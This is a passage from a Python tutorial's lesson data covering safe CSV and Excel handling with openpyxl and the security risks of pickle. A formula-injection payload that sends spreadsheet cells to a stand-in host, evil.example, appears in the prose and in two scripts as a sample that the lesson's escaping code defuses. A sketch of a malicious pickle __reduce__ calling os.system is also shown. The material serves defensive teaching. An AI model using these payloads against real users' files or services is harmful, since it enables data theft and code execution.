      c: ["key","Convert each column on purpose, collect errors with the line, and leave postcodes as text."], on: ["rows"], o: {"mem":{"l":"Everything is text","c":["01067 as int","1067","another town"],"hl":[2]}},
      f: [["rows","mem","good","1067"]], note: "errors.append((reader.line_num, \"price\", \"abc\", \"not a number\"))", m: ["01067 as int","1067","another town"] },
    { tag: "CONCEPT", n: "Dialects", h: "What if there are semicolons?", 
      p: ["In countries that write numbers as `3,50`, the comma is taken, so Excel uses the semicolon there. Others use the tabulator. A set of such rules is called a dialect: `delimiter`, `quotechar`, `doublequote`, `escapechar`, `lineterminator`. You hand them over directly, `csv.reader(f, delimiter=\";\")`, or register them under a name. Built in are `excel`, `excel-tab` and `unix`.",
          "`csv.Sniffer().sniff(sample)` guesses the separator from a sample. It is handy for a tool in which a person sees the result, and risky for an import at night: with few rows, or many commas in the texts, it guesses wrongly or raises an error. If you know the sender, write the dialect down. If you want to guess, limit it, `sniff(sample, delimiters=\";,\\t\")`, and then check whether the expected columns are there. Numbers need their own treatment: `\"1.234,50\"` is not a number for Python before you have changed it."],
      c: ["key","Known sender: fixed dialect. Guess only with a check of the header afterwards."], on: ["rules"], o: {"mem":{"l":"Dialects","c":["id;price and 1;3,50","delimiter=\";\"","\"3,50\" → Decimal(\"3.50\")"],"hl":[2]}},
      f: [["rules","mem","good","delimiter=\";\""]], note: "csv.reader(f, delimiter=\";\")", m: ["id;price and 1;3,50","delimiter=\";\"","\"3,50\" → Decimal(\"3.50\")"] },
    { tag: "PROBLEM", n: "Strange letters", h: "Why does it say MÃ¼ller?", 
      p: ["A CSV does not say in which encoding it was written. `MÃ¼ller` means: written as UTF-8, read as cp1252. A UnicodeDecodeError means the reverse: written by an old program in cp1252 and read as UTF-8. So always give an `encoding`, and never `errors=\"ignore\"`, since this deletes letters from the names of people without telling anybody. If you do not know it, try UTF-8 first: other encodings with umlauts are practically never valid UTF-8 by accident. After that cp1252.",
          "And there is the byte order mark, BOM: three bytes at the start with which Excel marks UTF-8. If you read with `utf-8`, the first column is called `\\ufeffid`, and `row[\"id\"]` is a KeyError, although you see `id` in the output. `encoding=\"utf-8-sig\"` removes it if it is there. For writing it is the other way round: if people open your CSV by double click in Excel, write `utf-8-sig`, otherwise Excel often shows wrong umlauts."],
      c: ["warn","KeyError 'id' although it stands there? Print `repr`: `'\\ufeffid'`. Read with `utf-8-sig`."], bad: ["file"], o: {"mem":{"l":"Strange letters","c":["UTF-8 with BOM","read as utf-8: '\\ufeffid'","read as utf-8-sig: 'id'"],"hl":[2]}},
      f: [["file","mem","bad","read as utf-8: '\\ufeffid'"]], note: "open(path, newline=\"\", encoding=\"utf-8-sig\")", m: ["UTF-8 with BOM","read as utf-8: '\\ufeffid'","read as utf-8-sig: 'id'"] },
    { tag: "CASE", n: "What Excel does with your file", h: "Why are the numbers different afterwards?", 
      p: ["Whoever opens a CSV by double click lets Excel guess. `01067` becomes 1067. A long number such as `4012345678901234567` becomes 4.01235E+18, and the last digits are gone, since Excel keeps only 15 of them. `3-4` or `MAR1` becomes a date; researchers renamed several genes for exactly this reason. If the person then saves, the damage is in the file, and it comes back to you.",
          "You cannot prevent this with quotes: Excel ignores them when guessing. What helps is to send a real Excel file, in which a cell is marked as text, or to explain the import by “Data, from text”. And when you receive files back: check IDs against the database, and refuse what has become shorter. Never use names or numbers from such a file as a key without this check. It is no fault of the user, and an import that tells them kindly in which row something was changed saves everyone an afternoon."],
      c: ["key","Excel guesses types. IDs and postcodes only survive in a real xlsx with text cells."], on: ["person"], o: {"mem":{"l":"What Excel does with your file","c":["01067 · 3-4 · 4012345678901234567","double click","1067 · 3 April · 4.01235E+18"],"hl":[2]}},
      f: [["person","mem","good","double click"]], note: "cell.number_format = \"@\"   # text", m: ["01067 · 3-4 · 4012345678901234567","double click","1067 · 3 April · 4.01235E+18"] },
    { tag: "PROBLEM", n: "Formula injection", h: "How does a name become an attack?", 
      p: ["A stranger registers with the name `=HYPERLINK(\"http://evil.example/?x=\"&A1,\"click\")`. For your website this is only text. But at the end of the month somebody exports all users as CSV and opens them in Excel. There a cell that begins with `=` is a formula. It can lure people to a link and send contents of other cells along with it. With `+`, `-`, `@`, a tabulator or a carriage return at the start the same can happen.",
          "This is called CSV injection or formula injection, and is one of the usual findings in a security test. The defence: put a `'` before such values on export, so that they are shown as text. This changes the data, so do it only in files for people, not for other programs. Negative numbers must be excepted if they are real numbers: check the type, not the text. In an xlsx, write the cell expressly as text. And quotes in the CSV do not help, because Excel removes them before it looks."],
      c: ["warn","Text from strangers beginning with `= + - @` is a formula in Excel. Put a `'` before it."], bad: ["person"], o: {"mem":{"l":"Formula injection","c":["=HYPERLINK(…) as a name","CSV, opened in Excel","a formula runs"],"hl":[2]}},
      f: [["person","mem","bad","CSV, opened in Excel"]], note: "if isinstance(v, str) and v.startswith((\"=\", \"+\", \"-\", \"@\", \"\\t\", \"\\r\")): v = \"'\" + v", m: ["=HYPERLINK(…) as a name","CSV, opened in Excel","a formula runs"] },
    { tag: "CONCEPT", n: "Inside an xlsx", h: "What is an Excel file?", 
      p: ["An `.xlsx` is a zip archive with XML files in it. Rename it, unpack it, and you see `xl/worksheets/sheet1.xml`. So `csv` cannot read it, and a text editor shows garbage. It has what CSV lacks: types, several sheets, formulas, formats, widths. The old `.xls` is something entirely different, a binary format. In Python `openpyxl` reads and writes xlsx, and pandas uses it inside for `read_excel`.",
          "Cells have a value and a type: number, text, truth value, date, formula. A date is stored as a number, days since 1900, and only the format makes a date out of it. A formula contains two things: the text `=A1+B1`, and the result that Excel calculated last. openpyxl gives you one or the other, depending on `data_only`. It calculates nothing itself. So a file that you wrote with openpyxl contains no results until a real Excel has opened and saved it."],
      c: ["key","xlsx = zip with XML, with types. openpyxl does not calculate formulas."], on: ["file"], o: {"mem":{"l":"Inside an xlsx","c":["=1+2 written by openpyxl","read with data_only=True","None"],"hl":[2]}},
      f: [["file","mem","good","read with data_only=True"]], note: "zipfile.ZipFile(\"report.xlsx\").namelist()", m: ["=1+2 written by openpyxl","read with data_only=True","None"] },
    { tag: "SOLUTION", n: "Excel with openpyxl", h: "How do you read and write it?", 
      p: ["Reading: `wb = load_workbook(path, data_only=True)`, then `ws = wb[\"Orders\"]`, and `for row in ws.iter_rows(min_row=2, values_only=True)`. You get tuples with Python values, dates as `datetime`, empty cells as `None`. For large files `read_only=True` reads row by row and saves a lot of memory; close the workbook at the end. Expect human files: blank rows, a title above the header, merged cells, a sum at the bottom.",
          "Writing: `wb = Workbook()`, `ws.append([...])` for each row, `wb.save(path)`. For many rows `Workbook(write_only=True)`. A few lines make a list into something people like: a bold header, `ws.freeze_panes = \"A2\"`, a filter with `ws.auto_filter.ref = ws.dimensions`, a sensible width. And beware: a text beginning with `=` automatically becomes a formula. With data from strangers set `cell.data_type = \"s\"` afterwards, then it stays text. More than 1,048,576 rows do not fit on a sheet."],
      c: ["key","`iter_rows(values_only=True)` for reading, `append` for writing, `read_only` and `write_only` for large ones."], on: ["rows"], o: {"mem":{"l":"Excel with openpyxl","c":["\"=HYPERLINK(…)\" in append","automatically a formula","cell.data_type = \"s\": text"],"hl":[2]}},
      f: [["rows","mem","good","automatically a formula"]], note: "for id_, town in ws.iter_rows(min_row=2, values_only=True): ...", m: ["\"=HYPERLINK(…)\" in append","automatically a formula","cell.data_type = \"s\": text"] },
    { tag: "CASE", n: "Large files and downloads", h: "How do you export a million rows?", 
      p: ["`csv.reader` reads row by row, so ten gigabytes are no problem, as long as you do not collect them in a list. For databases there is an even better way: PostgreSQL reads CSV itself with `COPY`, much faster than single INSERTs. A single value may have at most 131,072 characters, otherwise “field larger than field limit”; `csv.field_size_limit` raises this. Mostly the message means something else: a quote that was opened and never closed, which swallows the rest of the file.",
          "For a download from a website, do not build the whole file in memory. Write each row into a small buffer, and send it immediately: in Django with `StreamingHttpResponse`, in FastAPI with `StreamingResponse`, both take a generator. Then the first bytes arrive at once, and the memory stays small. With very long exports a background job is better, which puts the file into a storage and sends a link. And set `Content-Disposition` with a file name, so that the browser saves it."],
      c: ["key","Row by row, reading as well as sending. For the database `COPY`."], on: ["file"], o: {"mem":{"l":"Large files and downloads","c":["generator of rows","one row in the buffer","sent at once, little memory"],"hl":[2]}},
      f: [["file","mem","good","one row in the buffer"]], note: "yield buffer.getvalue(); buffer.seek(0); buffer.truncate(0)", m: ["generator of rows","one row in the buffer","sent at once, little memory"] },
    { tag: "THEORY", n: "CSV, Excel or Parquet?", h: "Which one do you offer?", 
      p: ["CSV: everybody can read it, also in twenty years, with every tool. In return no types, no rules for encoding, large. Good for simple tables between different systems. Excel: for people who go on working with it, with types, several sheets and formats. In return slow, limited, and full of surprises. Parquet: for programs and analysis. It stores by column, compressed, with types, and reads only the columns you need; nobody can open it by double click.",
          "Between two of your own programs, choose neither CSV nor Excel, if you can. JSON Lines keeps numbers, truth values and nesting; Parquet keeps everything a table needs. If it has to be CSV, write the rules down: UTF-8, comma, header, dates in ISO form, point in decimal numbers, how empty differs from missing. Five lines of agreement save weeks of guessing. And send a sample file along, with a comma, a quote, a line break and an umlaut in it."],
      c: ["key","People: Excel. Everybody: CSV with written rules. Programs: Parquet or JSON Lines."], on: ["file"], o: {"mem":{"l":"CSV, Excel or Parquet?","c":["who opens it?","person · foreign system · own program","xlsx · csv · parquet"],"hl":[2]}},
      f: [["file","mem","good","person · foreign system · own program"]], note: "rules: UTF-8, comma, header, 2026-05-01, 3.50", m: ["who opens it?","person · foreign system · own program","xlsx · csv · parquet"],
      table: [["Format","Types","Good for"],["CSV","none","exchange with everybody"],["xlsx","yes","people"],["Parquet","yes, by column","analysis, large data"]] },
    { tag: "INTERVIEW", n: "Asked in interviews", h: "“Build an import for customer lists.”", 
      p: ["“Who sends the file, how often, how large? What happens with bad rows, all or nothing? May it be imported twice?” Then the way: fixed dialect with `utf-8-sig`, `DictReader`, check the header, convert each row, collect errors with line numbers. Good rows in blocks of a thousand into the database, in one transaction, with an upsert by customer number, so that a second import does no harm. At the end a report that a person understands: 9,950 imported, 50 refused, here is why.",
          "Follow-ups you should expect: “Why not `split`?” Commas, quotes, line breaks. “A file of 5 GB?” Row by row, or `COPY` into a staging table and check there with SQL. “And the export?” Row by row, and protect against formulas. “Somebody uploads an xlsx with the ending .csv?” It begins with `PK`, since it is a zip; recognise it and say so kindly. Limit the size, for an xlsx also the unpacked one."],
      c: ["key","Dialect, header, types per row, errors with lines, upsert, report."], on: ["rows"], o: {"mem":{"l":"Asked in interviews","c":["10,000 rows, 50 bad","collect errors","“line 17, price: not a number”"],"hl":[2]}},
      f: [["rows","mem","good","collect errors"]], note: "INSERT … ON CONFLICT (customer_no) DO UPDATE", m: ["10,000 rows, 50 bad","collect errors","“line 17, price: not a number”"] },
    { tag: "RECAP", n: "The rules", h: "What do you take along?", 
      p: ["Read and write CSV files with the `csv` module, never with `split`. Always `newline=\"\"` and an `encoding`; `utf-8-sig` if Excel is involved. Names instead of numbers through `DictReader`, and check the header before the first row. Every value is text: convert on purpose, leave postcodes and IDs as they are, and collect errors with the line number.",
          "On export for people, defuse values that begin with `=`, `+`, `-` or `@`. Excel guesses types and destroys long numbers; if this matters, send an xlsx with text cells. openpyxl reads and writes it but calculates nothing. Work row by row, also for downloads. And if you may choose: Excel for people, Parquet or JSON Lines for programs, CSV with written rules for everybody else. Test with a sample file that contains all difficult cases."],
      c: ["key","`newline=\"\"`, encoding, header, types, line numbers, formulas."], on: ["file"], o: {"mem":{"l":"The rules","c":["test row","comma, quote, line break, umlaut, \"=1+1\", 007","there and back the same"],"hl":[2]}},
      f: [["file","mem","good","comma, quote, line break, umlaut, \"=1+1\", 007"]], note: "open(path, \"w\", newline=\"\", encoding=\"utf-8-sig\")", m: ["test row","comma, quote, line break, umlaut, \"=1+1\", 007","there and back the same"],
      table: [["Trouble","Remedy"],["empty rows on Windows","newline=\"\""],["\\ufeffid","utf-8-sig"],["01067 → 1067","keep as text"],["=HYPERLINK","' in front"]] },
  ],
  code: { title: 'PYTHON', name: "read_carefully.py", src: `import csv
import io
from decimal import Decimal, InvalidOperation

line = '7,"Miller, Smith & Co","say ""hi"""'
print("split:", len(line.split(",")), "pieces | csv:", next(csv.reader([line])))

text = 'id,note\\r\\n1,"two\\r\\nlines"\\r\\n2,x\\r\\n'
reader = csv.reader(io.StringIO(text, newline=""))
print("rows:", [(reader.line_num, row) for row in reader])

print("too short, too long:", list(csv.DictReader(["id,town", "1", "2,Bonn,extra", ""])))

data = "id,town\\n1,Köln\\n".encode("utf-8-sig")
for enc in ("cp1252", "utf-8", "utf-8-sig"):
    row = next(csv.DictReader(io.StringIO(data.decode(enc), newline="")))
    print(f"{enc:10}", row)

FILE = """Id ;Town;Price
1;Köln;1.234,50
2;Bonn;abc
01067;Dresden;3,00
4;Rome
"""

def number(s):                                           # 1.234,50 → Decimal("1234.50")
    try:
        return Decimal(s.replace(".", "").replace(",", "."))
    except InvalidOperation:
        raise ValueError(f"{s!r} is not a number") from None

def load(f, types, **dialect):
    reader = csv.DictReader(f, **dialect)
    reader.fieldnames = [n.strip().lower() for n in reader.fieldnames or ()]
    if missing := types.keys() - set(reader.fieldnames):
        raise ValueError(f"missing columns: {sorted(missing)}")
    good, errors = [], []
    for row in reader:
        out = {}
        for name, convert in types.items():
            try:
                if row[name] is None:
                    raise ValueError("missing")
                out[name] = convert(row[name])
            except ValueError as e:
                errors.append((reader.line_num, name, str(e)))
        if len(out) == len(types):
            good.append(out)
    return good, errors

good, errors = load(io.StringIO(FILE), {"id": str, "town": str, "price": number}, delimiter=";")
for row in good:
    print("good:", row)
for e in errors:
    print("line {}, {}: {}".format(*e))
try:
    load(io.StringIO(FILE), {"id": str, "email": str}, delimiter=";")
except ValueError as e:
    print(e)
for sample in ("a;b\\n1;2,5\\n3;4,5\\n", FILE):
    try:
        print("sniffed:", repr(csv.Sniffer().sniff(sample, delimiters=";,\\t").delimiter))
    except csv.Error as e:                               # the short row in our file is enough to confuse it
        print("Sniffer:", e)`, out: `split: 4 pieces | csv: ['7', 'Miller, Smith & Co', 'say "hi"']
rows: [(1, ['id', 'note']), (3, ['1', 'two\\r\\nlines']), (4, ['2', 'x'])]
too short, too long: [{'id': '1', 'town': None}, {'id': '2', 'town': 'Bonn', None: ['extra']}]
cp1252     {'ï»¿id': '1', 'town': 'KÃ¶ln'}
utf-8      {'\\ufeffid': '1', 'town': 'Köln'}
utf-8-sig  {'id': '1', 'town': 'Köln'}
good: {'id': '1', 'town': 'Köln', 'price': Decimal('1234.50')}
good: {'id': '01067', 'town': 'Dresden', 'price': Decimal('3.00')}
line 3, price: 'abc' is not a number
line 5, price: missing
missing columns: ['email']
sniffed: ';'
Sniffer: Could not determine delimiter
` },
  codes: [{ title: 'PYTHON', name: "export_safely.py", src: `import csv
import io

def safe(v):                                             # only for files that people open
    if isinstance(v, str) and v.startswith(("=", "+", "-", "@", "\\t", "\\r")):
        return "'" + v
    return v

def export(rows, fields):
    """Yield the file piece by piece: one row in memory."""
    buffer = io.StringIO(newline="")
    writer = csv.DictWriter(buffer, fields, extrasaction="ignore")
    writer.writeheader()
    first = True
    for row in rows:
        writer.writerow({k: safe(row.get(k)) for k in fields})
        yield buffer.getvalue().encode("utf-8-sig" if first else "utf-8")
        first = False
        buffer.seek(0)
        buffer.truncate(0)
    if first:                                            # no rows: only the header
        yield buffer.getvalue().encode("utf-8-sig")

users = [
    {"id": 1, "name": "Ann, Miller", "balance": -5, "password": "secret"},
    {"id": 2, "name": '=HYPERLINK("http://evil.example/?x="&A1,"click")', "balance": 3.5},
    {"id": 3, "name": "two\\nlines", "balance": None},
]
pieces = list(export(users, ["id", "name", "balance"]))
print("pieces:", len(pieces), "| starts with a BOM:", pieces[0][:3])
for piece in pieces:
    print(piece)

back = list(csv.DictReader(io.StringIO(b"".join(pieces).decode("utf-8-sig"), newline="")))
print("read again:", back[0], back[2])
try:
    csv.DictWriter(io.StringIO(), ["id"]).writerow({"id": 1, "nmae": "typing error"})
except ValueError as e:
    print("ValueError:", e)
try:
    list(csv.reader(io.StringIO('1,"never closed\\n' + "2,x\\n" * 50_000)))
except csv.Error as e:
    print("an open quote swallows the file:", e)`, out: `pieces: 3 | starts with a BOM: b'\\xef\\xbb\\xbf'
b'\\xef\\xbb\\xbfid,name,balance\\r\\n1,"Ann, Miller",-5\\r\\n'
b'2,"\\'=HYPERLINK(""http://evil.example/?x=""&A1,""click"")",3.5\\r\\n'
b'3,"two\\nlines",\\r\\n'
read again: {'id': '1', 'name': 'Ann, Miller', 'balance': '-5'} {'id': '3', 'name': 'two\\nlines', 'balance': ''}
ValueError: dict contains fields not in fieldnames: 'nmae'
an open quote swallows the file: field larger than field limit (131072)
` }, { title: 'PYTHON', name: "excel.py", lib: "openpyxl", src: `import io
import zipfile
from datetime import date, datetime
from openpyxl import Workbook, load_workbook
from openpyxl.styles import Font

wb = Workbook()
ws = wb.active
ws.title = "Orders"
ws.append(["id", "name", "day", "price", "with tax"])
for id_, name, day, price in [("01067", "Ann", date(2026, 5, 1), 10.0), ("2", '=HYPERLINK("http://evil.example")', date(2026, 5, 2), 20.0)]:
    ws.append([id_, name, day, price, f"=D{ws.max_row + 1}*1.19"])
    ws.cell(ws.max_row, 2).data_type = "s"               # text from strangers is never a formula
for cell in ws[1]:
    cell.font = Font(bold=True)
ws.freeze_panes = "A2"
ws.auto_filter.ref = ws.dimensions
file = io.BytesIO()
wb.save(file)

print("starts with:", file.getvalue()[:2], "| inside:", [n for n in zipfile.ZipFile(file).namelist() if "sheet" in n])
for data_only in (False, True):
    ws = load_workbook(file, data_only=data_only)["Orders"]
    print("data_only =", data_only)
    for row in ws.iter_rows(min_row=2, values_only=True):
        print("  ", [v.date().isoformat() if isinstance(v, datetime) else v for v in row])
print("types:", [c.data_type for c in load_workbook(file)["Orders"][3]], "(s text, d date, n number, f formula)")
big = load_workbook(file, read_only=True)                # row by row, for large files
print("sum:", sum(r[3] for r in big["Orders"].iter_rows(min_row=2, values_only=True)))
big.close()`, out: `starts with: b'PK' | inside: ['xl/worksheets/sheet1.xml']
data_only = False
   ['01067', 'Ann', '2026-05-01', 10, '=D2*1.19']
   ['2', '=HYPERLINK("http://evil.example")', '2026-05-02', 20, '=D3*1.19']
data_only = True
   ['01067', 'Ann', '2026-05-01', 10, None]
   ['2', '=HYPERLINK("http://evil.example")', '2026-05-02', 20, None]
types: ['s', 's', 'd', 'n', 'f'] (s text, d date, n number, f formula)
sum: 30
` }],
  quiz: [["On Windows your CSV has an empty row after each row. Why?",["The data contains empty rows","`newline=\"\"` is missing in `open`","Excel adds them"],1,"The module writes \\r\\n itself, and without newline=\"\" Windows makes \\r\\r\\n of it."],["The output shows the column `id`, but `row[\"id\"]` is a KeyError. What is it?",["A byte order mark: the name is '\\ufeffid'","The column is empty","`DictReader` is broken"],0,"Read with `utf-8-sig`, and the mark is gone."],["You wrote `=A1+B1` with openpyxl and read it with `data_only=True`. What do you get?",["The sum","The formula as text","None"],2,"openpyxl does not calculate. The result is only there after Excel has saved the file."]],
  cheat: ["`with open(p, newline=\"\", encoding=\"utf-8-sig\") as f: for row in csv.DictReader(f): …`","Rules: quotes around values with separator, quote or line break; a quote inside is doubled.","DictReader: value `None` = row too short, key `None` = row too long. `reader.line_num` = line of the file.","Everything is text: `int`, `Decimal`, `date.fromisoformat` on purpose. Postcodes and IDs stay text.","Semicolon: `delimiter=\";\"`. Guess: `csv.Sniffer().sniff(sample, delimiters=\";,\\t\")`, then check the header.","Export for people: `'` before `= + - @`, `utf-8-sig`, row by row.","openpyxl: `load_workbook(p, data_only=True)`, `ws.iter_rows(min_row=2, values_only=True)`, `ws.append(row)`.","Large: `read_only=True`, `write_only=True`; database: `COPY`. Programs: Parquet, JSON Lines."],
}),
/* == end csv-excel == */
/* == pickle-copyreg == */
'pickle-copyreg': lesson({
  min: 27,
  learn: ["Say what pickle stores and what it does not","Explain why `pickle.loads` runs foreign code","Control the process with `__getstate__`, `__setstate__` and `__reduce__`","Keep old pickles readable after a change of the class","Protect yourself where pickle cannot be avoided","Choose a safe alternative"],
  met: ["Input", "Operation", "Result"],
  boxes: [["obj","The object","box","class and state"],["bytes","The stream","list","a small program"],["load","loads","gear","carries it out"],["evil","The attacker","warn","writes the program"]],
  extra: {"mem":{"k":"chips","x":500,"y":300,"w":800,"l":"TRACE","c":[]}},
  steps: [
    { tag: "SETUP", n: "Save everything in one line", h: "What could be wrong with something so handy?", 
      p: ["`pickle.dumps(x)` turns nearly every Python object into bytes, and `pickle.loads(b)` turns the bytes back into the object. Dates, sets, tuples, your own classes, objects that point to each other in a circle: no `default`, no model, no thinking about types. Whoever has just struggled with JSON finds this wonderful. Caches use it, `multiprocessing` sends every argument with it, and thousands of models from machine learning lie on disks in this form.",
          "But the documentation begins with a red box: never load data that you do not trust. This is not the usual caution about broken data. A pickle is not a description of an object but a small program that builds it, and `loads` carries out this program. Whoever writes the bytes decides what runs on your computer. This lesson shows how it works, how you control it, and when you should take something else."],
      c: ["key","Handy inside your own four walls. Never for bytes that come from somebody else."], on: ["obj"], o: {"mem":{"l":"Save everything in one line","c":["object","dumps: a small program","loads: carries it out"],"hl":[2]}},
      f: [["obj","mem","good","dumps: a small program"]], note: "pickle.loads(pickle.dumps(x))", m: ["object","dumps: a small program","loads: carries it out"] },
    { tag: "CONCEPT", n: "What is in it?", h: "What does a pickle of your object contain?", 
      p: ["For an object of your class, the stream contains the **name** of the class, `shop.models.Order`, and its state, normally the `__dict__`. The code of the class is not in it. When loading, Python imports the module, takes the class by its name, creates an object **without calling `__init__`**, and fills the `__dict__`. So checks in `__init__` do not run, and whatever it would have opened or registered is missing.",
          "Functions and classes are stored by name only, too. That is why a `lambda` or a class within a function cannot be pickled: nobody could find it again by its name. Files, sockets, locks, generators, modules and database connections do not work either, for their state lies in the operating system or in the running program. Objects that occur several times are stored once, and circles are preserved, which JSON cannot do. With `pickletools.dis` you can look at the stream."],
      c: ["key","Name of the class plus state. No code, and `__init__` is not called."], on: ["bytes"], o: {"mem":{"l":"What is in it?","c":["Order(7, \"new\")","\"shop.models Order\" + {\"id\": 7, \"state\": \"new\"}","import, create, fill"],"hl":[2]}},
      f: [["bytes","mem","good","\"shop.models Order\" + {\"id\": 7, \"state\": \"new\"}"]], note: "PicklingError: Can't pickle <function <lambda>>", m: ["Order(7, \"new\")","\"shop.models Order\" + {\"id\": 7, \"state\": \"new\"}","import, create, fill"] },
    { tag: "PROBLEM", n: "A program from a stranger", h: "How does loading become an attack?", 
      p: ["A class may say how it wants to be rebuilt: `__reduce__` returns a function and its arguments. When loading, pickle calls exactly this function. Nothing says that the function must belong to the class. If it is `os.system` and the argument a command, the command runs, with the rights of your process, during `loads`, before you can check anything. The attacker does not even need your class; a few lines on their computer produce the bytes.",
          "So it is no use to check the type of the result afterwards, nor to wrap `loads` in `try`. It is not a bug that will be repaired; it is how pickle works. Everywhere bytes come from outside, it is a complete takeover: a cookie, an upload, a message queue others can write to, a cache such as Redis without a password, a model file from the internet. The same applies to `shelve`, `joblib.load`, `pandas.read_pickle`, and to `torch.load` with `weights_only=False`."],
      c: ["warn","`pickle.loads` on foreign bytes = running a foreign program. No check afterwards helps."], bad: ["evil"], o: {"mem":{"l":"A program from a stranger","c":["bytes from an upload","loads calls the function named in them","os.system(…) with your rights"],"hl":[2]}},
      f: [["evil","mem","bad","loads calls the function named in them"]], note: "def __reduce__(self): return (os.system, (\"…\",))", m: ["bytes from an upload","loads calls the function named in them","os.system(…) with your rights"] },
    { tag: "CONCEPT", n: "A small machine", h: "How does loading work inside?", 
      p: ["A pickle is a sequence of instructions for a simple machine with a stack and a memory. “Put the number 7 on the stack. Fetch the thing named `builtins.print`. Make a tuple of the last values. Call the function with it. Stop.” The two instructions that matter are the one that fetches something by name, GLOBAL or STACK_GLOBAL, and the one that calls it, REDUCE. With them you can reach everything that can be imported.",
          "Look at a stream with `python -m pickletools file.pkl`, or with `pickletools.dis(data)`. This only reads and runs nothing, so it is allowed even with suspicious files. The memory of the machine is what preserves identity: if the same object comes a second time, there is only a reference to it. So two names for one list are still two names for one list after loading, while JSON makes two lists out of it."],
      c: ["key","Two instructions are enough for everything: fetch by name, and call. `pickletools.dis` shows them without running anything."], on: ["load"], o: {"mem":{"l":"A small machine","c":["STACK_GLOBAL \"builtins print\"","args: (\"hi\",)","REDUCE: print(\"hi\")"],"hl":[2]}},
      f: [["load","mem","good","args: (\"hi\",)"]], note: "pickletools.dis(data)", m: ["STACK_GLOBAL \"builtins print\"","args: (\"hi\",)","REDUCE: print(\"hi\")"] },
    { tag: "SOLUTION", n: "State without the lock", h: "How do you leave something out?", 
      p: ["Your class has an open connection, a lock, a large cache. The first two cannot be pickled, the third should not be. So define `__getstate__`: it returns what is to be stored, mostly a copy of the `__dict__` without the troublesome fields. Take a copy, `self.__dict__.copy()`, otherwise you delete the field from the living object. `__setstate__(state)` gets this value when loading, fills the object, and creates anew what was missing.",
          "Typical are three lines each. Without `__setstate__` the dictionary simply becomes the `__dict__`, and the field that was left out is missing: an AttributeError much later, at the first use. Passwords and tokens do not belong into the state either, since a pickle is not encrypted, and anybody can read it. The same methods are used by the `copy` module: `copy.copy` and `copy.deepcopy` go the same way, unless there is a `__copy__`."],
      c: ["key","`__getstate__`: copy without the field. `__setstate__`: fill, and create the field anew."], on: ["obj"], o: {"mem":{"l":"State without the lock","c":["{\"n\": 5, \"lock\": <lock>}","__getstate__: {\"n\": 5}","__setstate__: n and a new lock"],"hl":[2]}},
      f: [["obj","mem","good","__getstate__: {\"n\": 5}"]], note: "state = self.__dict__.copy(); del state[\"lock\"]; return state", m: ["{\"n\": 5, \"lock\": <lock>}","__getstate__: {\"n\": 5}","__setstate__: n and a new lock"] },
    { tag: "CONCEPT", n: "reduce and copyreg", h: "How do you decide about the rebuilding itself?", 
      p: ["`__reduce__` returns a tuple: a callable, its arguments, and if you like the state for afterwards. With it an object is built through its normal constructor, `return (Money, (self.amount, self.currency))`, and then the checks run too. It is useful for immutable classes, for objects that exist only once, and for classes written in C. For most purposes `__getstate__` is enough, or `__getnewargs__` if only `__new__` needs arguments.",
          "And if the class does not belong to you? `copyreg.pickle(TheClass, function)` registers a function that returns the same tuple, for the whole process. For a single pickler there is `dispatch_table`, or a subclass of `Pickler` with `reducer_override`. With `persistent_id` you can store a reference instead of the object, for example “customer 7 in the database”, and look it up when loading. You rarely need all this, but you will meet it when reading libraries."],
      c: ["key","`__reduce__` returns (callable, arguments). `copyreg` does the same for foreign classes."], on: ["load"], o: {"mem":{"l":"reduce and copyreg","c":["Money(5, \"EUR\")","(Money, (5, \"EUR\"))","loading calls Money(5, \"EUR\")"],"hl":[2]}},
      f: [["load","mem","good","(Money, (5, \"EUR\"))"]], note: "copyreg.pickle(Connection, lambda c: (connect, (c.url,)))", m: ["Money(5, \"EUR\")","(Money, (5, \"EUR\"))","loading calls Money(5, \"EUR\")"] },
    { tag: "PROBLEM", n: "The class has changed", h: "Why can the file of last year not be read?", 
      p: ["Since only names are stored, the class of today must fit the state of yesterday. If you move `shop.models` to `shop.orders`, loading raises a ModuleNotFoundError or an AttributeError. If you rename a field, loading works, but the old object has the old field, and the error comes later. If you add a field, it is missing in old objects, although your `__init__` always sets it, since `__init__` is not called.",
          "What helps: write a version into the state, and let `__setstate__` convert old ones. Leave an alias at the old place when you move something. But the honest conclusion is another one: pickle is good for things that live briefly, between two processes of the same version, or as a cache that can be thrown away. For data that should outlive the program choose a format with a described shape. During a deployment two versions often run side by side, and exactly then a shared cache of pickles breaks."],
      c: ["warn","Pickle binds the data to names and fields of your code. Not for long storage."], bad: ["bytes"], o: {"mem":{"l":"The class has changed","c":["shop.models.Order → shop.orders.Order","old file","ModuleNotFoundError"],"hl":[2]}},
      f: [["bytes","mem","bad","old file"]], note: "def __setstate__(self, s): s.setdefault(\"currency\", \"EUR\"); self.__dict__.update(s)", m: ["shop.models.Order → shop.orders.Order","old file","ModuleNotFoundError"] },
    { tag: "CASE", n: "Between processes", h: "Where does pickle appear without being called?", 
      p: ["`ProcessPoolExecutor.submit(work, data)` pickles the function, by name, and the data, sends them to the other process, and there pickles the result again. From this come well-known messages: `Can't pickle <lambda>`, or a class from a notebook is not found. And it explains why more processes are sometimes slower: copying large data costs more than the work. Send a path, or an ID, instead of a data frame of a gigabyte.",
          "Here pickle is right: both sides are your own program in the same version, and nobody else can write in between. Protocol 5 can send large buffers, such as NumPy arrays, separately and without copying them. Other places are caches in Django, which pickles values in Redis, and older settings of Celery; today Celery uses JSON by default. Ask everywhere the same question: who else can write there? If the answer is “anybody in the network”, you have a hole."],
      c: ["key","`multiprocessing` pickles everything that crosses the border. There it is right, but not free."], on: ["obj"], o: {"mem":{"l":"Between processes","c":["main process","pickle: function name + data","worker, and the result back"],"hl":[2]}},
      f: [["obj","mem","good","pickle: function name + data"]], note: "pool.submit(work, \"path/to/file\")   # not the whole content", m: ["main process","pickle: function name + data","worker, and the result back"] },
    { tag: "CASE", n: "If you cannot avoid it", h: "How do you limit the damage?", 
      p: ["First way: a signature. Whoever writes the pickle puts an HMAC over the bytes with a secret key; whoever loads it checks first, with `hmac.compare_digest`, and only then calls `loads`. This proves that the bytes come from you and were not changed. It does not help if the key gets out, or if the writer itself takes in foreign objects. The check must come before `loads`, not after it.",
          "Second way: a list of what is allowed. In a subclass of `Unpickler` you override `find_class(module, name)` and let through only a few names. This stops the usual attacks, but the list must be short and consist of harmless classes: whoever allows `builtins` completely has also allowed `eval` and `exec`. The documentation shows this pattern. A list of forbidden things never works, for there are always other ways. For model files there is a better solution: formats that contain only numbers, such as `safetensors`."],
